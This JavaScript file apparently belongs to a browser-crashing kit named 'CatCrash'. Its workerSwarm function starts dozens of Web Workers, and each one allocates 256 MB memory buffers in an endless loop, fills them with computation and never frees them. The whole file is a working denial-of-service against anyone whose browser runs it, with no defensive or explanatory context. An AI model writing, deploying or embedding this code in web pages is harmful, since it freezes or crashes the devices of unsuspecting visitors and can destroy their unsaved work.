(function () {
    'use strict';

    const CC = window.CatCrash = window.CatCrash || {};

    const WORKER = `
        onmessage = function () {
            const b = [];
            const f = function () {
                while (true) {
                    try {
                        const s = new SharedArrayBuffer(1024 * 1024 * 256);
                        const v = new Float64Array(s);
                        for (let i = 0; i < v.length; i++) {
                            v[i] = Math.tan(Math.random()) * Math.exp(Math.random());
                        }
                        b.push(v);
                    } catch (e) {
                        b.push(new Uint8Array(1024 * 1024 * 128));
                    }
                }
            };
            f();
        };
    `;

    CC.workerSwarm = function () {
        const url = URL.createObjectURL(new Blob([WORKER], { type: 'application/javascript' }));
        const count = Math.min(64, Math.max(8, (navigator.hardwareConcurrency || 4) * 8));
        const workers = [];
        for (let i = 0; i < count; i++) {
            CC.try(function () {
                const w = new Worker(url);
                w.postMessage('go');
                workers.push(w);
            });
        }
        CC.workers = workers;
        CC.later(2000, function () { try { URL.revokeObjectURL(url); } catch (e) {} });
    };
})();
